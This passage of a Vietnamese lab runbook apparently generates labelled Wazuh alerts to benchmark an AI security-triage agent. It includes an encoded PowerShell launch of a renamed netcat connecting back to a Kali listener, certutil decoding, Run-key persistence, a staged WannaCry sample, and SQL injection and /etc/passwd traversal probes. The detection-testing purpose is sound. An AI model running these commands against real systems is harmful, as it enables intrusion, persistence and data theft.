# Trên Ubuntu 002
rm -f /tmp/kworker_cache.bin /tmp/mail_queue.dat /var/tmp/cron_sync.dat /tmp/upload_handler.php /var/tmp/net_sync.sh "$HOME/session_helper.py"
# Chờ 90 giây trên SOC Server rồi ghi mốc END_W5
sleep 90 && echo "END_W5=$(date -Iseconds)"
```

---

### Wave 6 — TP Endpoint Windows 10 `003` (Mã độc tĩnh + Sysmon LOLBins/Persistence)

- **Mục tiêu:** `TRUE_POSITIVE` · Ước tính **~75–95 mẫu**.
- **Rule kỳ vọng:** `554` (Lv.5), `550` (Lv.7), `92213` (Lv.15), `92207` (Lv.12), `92204` (Lv.9), `92203` (Lv.6), `92201` (Lv.9), `92210` (Lv.6), `92212` (Lv.14), `92057` (Lv.12), `92073` (Lv.6), `92018` (Lv.13), `92301` (Lv.12), `92302` (Lv.6).

**Bước 1 — Ghi mốc `START_W6` trên SOC Server & mở listener trên Kali IP phụ:**
```bash
# Trên SOC Server
echo "START_W6=$(date -Iseconds)"

# Trên Kali (mở cửa sổ riêng, gắn IP phụ 192.168.63.199 nếu chưa có)
sudo ip addr add 192.168.63.199/24 dev eth0 2>/dev/null || true
nc -lvnp 4444
```

**Bước 2 — Trên Windows 10 `003` (`victim2`), mở PowerShell và dán lần lượt từng khối:**

```powershell
# 1) Thả tĩnh wannacry.bin (GIỮ ĐUÔI .bin, KHÔNG CHẠY!) + thả chuỗi EICAR tĩnh
Copy-Item "C:\LabStaging\wannacry.bin" "C:\Users\victim2\Downloads\invoice_scan.bin" -Force

$e = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-' + 'STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
[IO.File]::WriteAllText("C:\Users\victim2\Downloads\doc_viewer.com", $e)
[IO.File]::WriteAllText("C:\Users\victim2\Desktop\patch_note.bat", $e)
[IO.File]::WriteAllText("$env:TEMP\svchost_upd.exe", $e)   # KHÔNG chạy! (Rule 92213 Lv.15, 92204 Lv.9, 92203 Lv.6)
```

```powershell
# 2) Nested PowerShell -EncodedCommand gọi nc.exe nối về Kali 192.168.63.199:4444 (Rule 92057 Lv.12, 92203 Lv.6)
Copy-Item "C:\LabStaging\nc.exe" "C:\Users\victim2\Downloads\sync_cli.exe" -Force
$pl = "Start-Process -FilePath 'C:\Users\victim2\Downloads\sync_cli.exe' -ArgumentList '192.168.63.199 4444' -WindowStyle Hidden"
$b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($pl))
powershell.exe -NoProfile -EncodedCommand $b64
Start-Sleep -Seconds 5
Get-Process -Name "sync_cli" -ErrorAction SilentlyContinue | Stop-Process -Force
```

```powershell
# 3) LOLBin certutil -decode (Rule 92073 Lv.6 cho .bin và Rule 92018 Lv.13 cho .exe — KHÔNG CHẠY file giải mã!)
$e = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-' + 'STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
[IO.File]::WriteAllText("$env:TEMP\raw_in.txt", $e)
certutil -encode "$env:TEMP\raw_in.txt" "$env:TEMP\pkg.b64" | Out-Null
certutil -decode "$env:TEMP\pkg.b64" "$env:TEMP\pkg.bin" | Out-Null       # Rule 92073 Lv.6
certutil -decode "$env:TEMP\pkg.b64" "$env:TEMP\pkg_drop.exe" | Out-Null  # Rule 92018 Lv.13 (KHÔNG CHẠY!)
```

```powershell
# 4) Drop script vào Users\Public + nén giả lập exfiltration (Rule 92207 Lv.12, 92210 Lv.6, 92212 Lv.14)
"Start-Sleep -Seconds 1; # stage placeholder" | Set-Content -Path "C:\Users\Public\sync_agent.vbs" -Encoding ASCII
"Write-Output 'collect_stub'" | Set-Content -Path "C:\Users\Public\collector.ps1" -Encoding UTF8
Compress-Archive -Path "$env:TEMP\raw_in.txt" -DestinationPath "C:\Users\Public\dump_2026.zip" -Force
```

```powershell
# 5) Registry Persistence Run key (Rule 92301 Lv.12 cho .vbs và Rule 92302 Lv.6 cho reg.exe .exe)
reg.exe add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v WinSyncHelper /t REG_SZ /d "C:\Users\Public\sync_agent.vbs" /f
reg.exe add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v NetSyncExec /t REG_SZ /d "C:\Users\Public\net_client.exe" /f
Start-Sleep -Seconds 10
# Xóa ngay 2 khóa Registry sau khi Wazuh ghi nhận
reg.exe delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v WinSyncHelper /f
reg.exe delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v NetSyncExec /f
```

```powershell
# 6) (Tùy chọn bổ sung) Kiểm thử phát hiện bằng Atomic Red Team — 8 mã an toàn kèm -Cleanup
#    Lưu ý: TUYỆT ĐỐI KHÔNG chạy Invoke-AtomicTest All và bỏ qua các nhóm phá hủy,
#    tắt Windows Defender hoặc dump credential (LSASS/SAM). Chỉ chạy trên VM đã chụp snapshot.
Import-Module "C:\AtomicRedTeam\invoke-atomicredteam\Invoke-AtomicRedTeam.psd1" -Force

$techniques = @(
  "T1082",      # System Information Discovery (Rule 92080)
  "T1518.001",  # Security Software Discovery (Rule 92077)
  "T1059.001",  # PowerShell Detection (Rules 92001/92057/92203)
  "T1059.003",  # Command Shell Detection (Rule 92002)
  "T1047",      # WMI Execution Detection (Rule 92070)
  "T1560.001",  # Archive via Utility (Rules 92067/92212)
  "T1140",      # Decode / Deobfuscate Detection (Rules 92073/92018)
  "T1547.001"   # Registry Run / Startup Detection (Rules 92301/92302/92225)
)

foreach ($t in $techniques) {
  Write-Host "=== Running $t ===" -ForegroundColor Cyan
  Invoke-AtomicTest $t -TestNumbers 1,2 -TimeoutSeconds 25
  Invoke-AtomicTest $t -TestNumbers 1,2 -Cleanup
}
```

> [!NOTE]
> **Minh bạch học thuật khi dùng Atomic Red Team:** Các alert sinh từ bước này sẽ có đường dẫn `C:\AtomicRedTeam\` trong telemetry. Khi viết báo cáo benchmark, hãy nêu rõ phương pháp sử dụng khung kiểm thử chuẩn **Red Canary Atomic Red Team**, đồng thời lọc bỏ các alert nhiễu phát sinh trong lúc tải/giải nén bộ khung khi chắt lọc `dataset_v1_verified.jsonl`.

**Bước 3 — Dọn file tạm, đóng listener Kali, chờ đẩy log và ghi `END_W6`:**
```powershell
# Trên Windows 10 003
Remove-Item "C:\Users\victim2\Downloads\invoice_scan.bin","C:\Users\victim2\Downloads\doc_viewer.com","C:\Users\victim2\Downloads\sync_cli.exe","C:\Users\victim2\Desktop\patch_note.bat" -Force -ErrorAction SilentlyContinue
Remove-Item "$env:TEMP\svchost_upd.exe","$env:TEMP\raw_in.txt","$env:TEMP\pkg.b64","$env:TEMP\pkg.bin","$env:TEMP\pkg_drop.exe" -Force -ErrorAction SilentlyContinue
Remove-Item "C:\Users\Public\sync_agent.vbs","C:\Users\Public\collector.ps1","C:\Users\Public\dump_2026.zip" -Force -ErrorAction SilentlyContinue
```
*(Đóng `nc -lvnp 4444` trên Kali bằng `Ctrl+C`.)*
```bash
# Chờ 90 giây trên SOC Server rồi ghi mốc END_W6
sleep 90 && echo "END_W6=$(date -Iseconds)"
```

---

### Wave 7 (Tùy chọn cho `--mode afc`) — Chuỗi hỗn hợp đa bước

- **Mục tiêu:** ~30–40 mẫu liên tục theo thời gian trong 3–5 phút để kiểm thử khả năng gom `Alert → Finding → Case` và giảm tải gọi SLM của chế độ `--mode afc`.
- **Lưu ý gắn nhãn:** Vì Wave này cố ý **xen kẽ** tấn công và thao tác sạch, hãy trích xuất Wave 7 ra file riêng `benchmark/data/afc_stream_raw.jsonl` rồi mở rà gắn nhãn tay `TRUE_POSITIVE`/`FALSE_POSITIVE` cho từng dòng (không gán chung 1 `--default-label`).

**Bước 1 — Ghi `START_W7` trên SOC Server:**
```bash
echo "START_W7=$(date -Iseconds)"
```

**Bước 2 — Chạy nối tiếp nhanh trong vòng 3–4 phút:**
1. **Kali:**
   ```bash
   sudo nmap -n -sS -Pn -T4 -p 1-100 --scan-delay 30ms 192.168.63.134
   curl -sS -m 2 -o /dev/null -A "sqlmap/1.7" "http://192.168.63.134:3000/rest/products/search?q=%27%20OR%201%3D1--" || true
   curl -sS -m 2 -o /dev/null "http://192.168.63.134/vulnerabilities/fi/?page=../../../../etc/passwd" || true
   ```
2. **Ubuntu `002` (xen 1 thao tác sạch + 1 thả tĩnh):**
   ```bash
   cp /usr/bin/date /tmp/clock_snapshot
   cp /opt/lab-staging/linux_payload.bin /tmp/cache_blob.bin   # KHÔNG chạy!
   ```
3. **Windows 10 `003` (1 thao tác sạch + 1 thao tác tấn công):**
   ```powershell
   Copy-Item "C:\Windows\System32\hostname.exe" "$env:TEMP\name_check.exe" -Force
   $p = "Write-Output 'stage_check'"
   $e = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($p))
   powershell.exe -NoProfile -EncodedCommand $e
   Start-Sleep -Seconds 5
   Remove-Item "$env:TEMP\name_check.exe" -Force -ErrorAction SilentlyContinue
   ```
4. **Dọn Ubuntu `002`:** `rm -f /tmp/clock_snapshot /tmp/cache_blob.bin`

**Bước 3 — Chờ 90 giây trên SOC Server rồi ghi `END_W7`:**
```bash
sleep 90 && echo "END_W7=$(date -Iseconds)"
```

---

## Mục 4 — Thu gom `alerts.json`, trích xuất & Kiểm đếm nghiệm thu

### 4.1. Copy log tươi từ container `soc-siem`

```bash
docker cp soc-siem:/var/ossec/logs/alerts/alerts.json benchmark/data/alerts_fresh.json
ls -lh benchmark/data/alerts_fresh.json
```

### 4.2. Trích xuất toàn bộ 6 Wave chính nối vào `dataset_v1_raw.jsonl`

Thay `<START_Wx>` và `<END_Wx>` bằng đúng các chuỗi `2026-12-19T...+07:00` bạn đã ghi lại:

```bash
# Wave 1 — FP Linux
python3 benchmark/extract_alerts.py \
  --input benchmark/data/alerts_fresh.json \
  --start "<START_W1>" --end "<END_W1>" \
  --default-label FALSE_POSITIVE --scenario benign_linux_admin \
  --max-per-rule 12 --output benchmark/data/dataset_v1_raw.jsonl --append

# Wave 2 — FP Windows 10 (nhiều FP khó Lv.10-15)
python3 benchmark/extract_alerts.py \
  --input benchmark/data/alerts_fresh.json \
  --start "<START_W2>" --end "<END_W2>" \
  --default-label FALSE_POSITIVE --scenario benign_win_admin \
  --max-per-rule 12 --output benchmark/data/dataset_v1_raw.jsonl --append

# Wave 3 — FP Mạng & Web
python3 benchmark/extract_alerts.py \
  --input benchmark/data/alerts_fresh.json \
  --start "<START_W3>" --end "<END_W3>" \
  --default-label FALSE_POSITIVE --scenario benign_net_web \
  --max-per-rule 12 --output benchmark/data/dataset_v1_raw.jsonl --append

# Wave 4 — TP Mạng & Web (cho phép tối đa 15 mẫu/rule để tận dụng nhiều chữ ký SID)
python3 benchmark/extract_alerts.py \
  --input benchmark/data/alerts_fresh.json \
  --start "<START_W4>" --end "<END_W4>" \
  --default-label TRUE_POSITIVE --scenario attack_net_web_kali \
  --max-per-rule 15 --output benchmark/data/dataset_v1_raw.jsonl --append

# Wave 5 — TP SSH & FIM Linux
python3 benchmark/extract_alerts.py \
  --input benchmark/data/alerts_fresh.json \
  --start "<START_W5>" --end "<END_W5>" \
  --default-label TRUE_POSITIVE --scenario attack_linux_ssh_fim \
  --max-per-rule 12 --output benchmark/data/dataset_v1_raw.jsonl --append

# Wave 6 — TP Endpoint Windows 10
python3 benchmark/extract_alerts.py \
  --input benchmark/data/alerts_fresh.json \
  --start "<START_W6>" --end "<END_W6>" \
  --default-label TRUE_POSITIVE --scenario attack_win_endpoint \
  --max-per-rule 15 --output benchmark/data/dataset_v1_raw.jsonl --append

# Wave 7 (Tùy chọn) — xuất RIÊNG cho kiểm thử chuỗi AFC (cần rà nhãn tay từng dòng)
python3 benchmark/extract_alerts.py \
  --input benchmark/data/alerts_fresh.json \
  --start "<START_W7>" --end "<END_W7>" \
  --default-label TRUE_POSITIVE --scenario mixed_afc_stream \
  --max-per-rule 25 --output benchmark/data/afc_stream_raw.jsonl
```

### 4.3. Lệnh kiểm đếm nghiệm thu nhanh `dataset_v1_raw.jsonl`

```bash
python3 - <<'PY'
import json, collections, re

PATH = "benchmark/data/dataset_v1_raw.jsonl"
LEAK_RE = re.compile(r"\b(benign|attack|benchmark|fake_malware|test_fp|test_tp)\b", re.I)

rows = [json.loads(line) for line in open(PATH, encoding="utf-8") if line.strip()]
gt = collections.Counter(r.get("ground_truth") for r in rows)
bands = collections.Counter()
rules = collections.Counter()
leaks = []

for r in rows:
    lbl = r.get("ground_truth", "UNKNOWN")
    lvl = int(r.get("rule_level", 0) or 0)
    band = "Lv.10+" if lvl >= 10 else "Lv.5-9"
    bands[(lbl, band)] += 1
    rules[(r.get("rule_id"), lvl, str(r.get("rule_description", ""))[:50])] += 1

    raw_str = json.dumps(r.get("raw_alert") or {}, ensure_ascii=False)
    m = LEAK_RE.search(raw_str)
    if m:
        leaks.append((r.get("sample_id"), m.group(0), r.get("rule_id")))

print(f"Tổng mẫu: {len(rows)} | Phân bố nhãn: {dict(gt)}")
print(f"Ma trận Level Band: {dict(sorted(bands.items()))}")
print(f"Số cặp (rule_id, rule_description) khác nhau: {len(rules)}")
print("Top 20 rule:")
for (rid, lvl, desc), cnt in rules.most_common(20):
    print(f"  - Rule {rid:>6} (Lv.{lvl:>2}): {cnt:>3} — {desc}")
if leaks:
    print(f"[CẢNH BÁO RÒ NHÃN] Phát hiện {len(leaks)} mẫu khớp từ khóa nhạy cảm (vd: {leaks[:10]})")
else:
    print("[OK] Không phát hiện từ khóa rò nhãn trong raw_alert.")
PY
```

**Tiêu chí đạt trước khi sang bước rà nhãn:**
- Tổng mẫu **>= 450** (lý tưởng 480–600 để lọc tinh xuống **250–300**).
- Tỷ lệ `TRUE_POSITIVE` / `FALSE_POSITIVE` cân đối quanh **45%–55%**.
- Đủ cả 4 ô: **`(FALSE_POSITIVE, Lv.10+)` >= 40**, **`(TRUE_POSITIVE, Lv.5-9)` >= 60**.
- Không có cảnh báo rò nhãn (`[OK]`) — nếu có, loại bỏ hoặc thay các mẫu bị gắn nhãn lộ.

### 4.4. Khôi phục lab và chuyển sang bước Benchmark

1. **Bật lại `soc-ai-agent`** và đưa 2 VM về snapshot sạch nếu muốn:
   ```bash
   docker start soc-ai-agent
   ```
2. Rà soát thủ công `benchmark/data/dataset_v1_raw.jsonl` → lọc chọn **250–300 mẫu chất lượng nhất**, kiểm tra đúng `ground_truth`, ghi `ground_truth_reason`, đổi `label_verified: true` và lưu thành **`benchmark/data/dataset_v1_verified.jsonl`**.
3. Chạy người phân loại mù bằng `benchmark/human_triage.py`, sau đó chạy bộ đánh giá:
   ```bash
   # 1. Benchmark chuẩn (độc lập từng alert để đối sánh 3 bên)
   python3 benchmark/run_benchmark.py \
     --input benchmark/data/dataset_v1_verified.jsonl \
     --run-name v1_qwen35 \
     --mode single

   # 2. Benchmark riêng kiến trúc AFC (Alert -> Finding -> Case)
   python3 benchmark/run_benchmark.py \
     --input benchmark/data/afc_stream_verified.jsonl \
     --run-name v1_qwen35_afc \
     --mode afc

   # 3. Xuất báo cáo kèm mục AFC đứng riêng ở cuối trang
   python3 benchmark/evaluate_report.py \
     --input benchmark/results/predictions_v1_qwen35.jsonl \
     --dataset benchmark/data/dataset_v1_verified.jsonl \
     --human benchmark/results/human_triage_v1.jsonl \
     --afc benchmark/results/predictions_v1_qwen35_afc.jsonl \
     --run-name v1_qwen35
   ```
